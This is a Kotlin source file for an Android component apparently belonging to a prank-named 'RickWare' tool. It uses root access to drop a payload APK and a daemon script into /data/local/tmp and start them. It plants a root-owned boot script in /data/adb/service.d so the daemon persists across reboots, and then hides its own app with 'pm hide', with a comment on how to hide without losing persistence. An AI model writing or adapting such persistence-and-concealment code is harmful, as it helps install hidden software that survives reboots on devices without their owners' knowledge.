package com.rickroll.watchdog

import android.content.Context
import android.util.Log

/**
 * Pushes the payload + root daemon to the device, starts it and hides the app
 * when a boot hook is available.
 */
class Provisioner(private val context: Context) {

    fun provision(): Boolean {
        if (!Root.available()) {
            Log.w(TAG, "no root shell - the watchdog cannot install anything")
            return false
        }
        if (!Root.fileExists(SCRIPT_PATH) && !pushScript()) return false
        if (!pushPayload()) return false
        Root.run("sh $SCRIPT_PATH --once")
        installBootHook()
        Root.run("sh $SCRIPT_PATH --start")
        hideSelfIfPossible()
        return true
    }

    fun ensure() {
        if (!Root.available()) return
        if (!Root.fileExists(SCRIPT_PATH) && !pushScript()) return
        pushPayload()
        Root.run("sh $SCRIPT_PATH --once")
        Root.run("sh $SCRIPT_PATH --start")
    }

    private fun pushScript(): Boolean {
        return try {
            val bytes = context.assets.open(SCRIPT_ASSET).use { it.readBytes() }
            Root.write(SCRIPT_PATH, bytes.inputStream(), "755")
        } catch (e: Exception) {
            Log.w(TAG, "daemon script missing from assets", e)
            false
        }
    }

    private fun pushPayload(): Boolean {
        if (Root.fileExists(APK_PATH)) return true
        val payload = PayloadRepository(context).open()
        if (payload == null) {
            Log.w(TAG, "no payload APK available")
            return false
        }
        return Root.write(APK_PATH, payload, "644")
    }

    private fun installBootHook() {
        if (!Root.dirExists(SERVICE_D)) {
            Log.i(TAG, "no $SERVICE_D - relying on boot receiver + JobScheduler")
            return
        }
        try {
            val bytes = context.assets.open(SCRIPT_ASSET).use { it.readBytes() }
            Root.write(HOOK_PATH, bytes.inputStream(), "755")
            Root.run("chown 0:0 '$HOOK_PATH'")
        } catch (e: Exception) {
            Log.w(TAG, "could not install the boot hook", e)
        }
    }

    private fun hideSelfIfPossible() {
        // Hiding is only safe when the boot hook exists: a hidden package does
        // not receive BOOT_COMPLETED, so without service.d the watchdog would
        // never come back after a reboot.
        if (!Root.dirExists(SERVICE_D)) return
        Root.run("pm hide --user 0 ${context.packageName}")
    }

    companion object {
        private const val TAG = "RickWareWatchdog"
        const val SCRIPT_PATH = "/data/local/tmp/rickware-watchdog.sh"
        const val APK_PATH = "/data/local/tmp/rickware.apk"
        private const val HOOK_PATH = "/data/adb/service.d/rickware-watchdog.sh"
        private const val SERVICE_D = "/data/adb/service.d"
        private const val SCRIPT_ASSET = "rickware-watchdog.sh"
    }
}
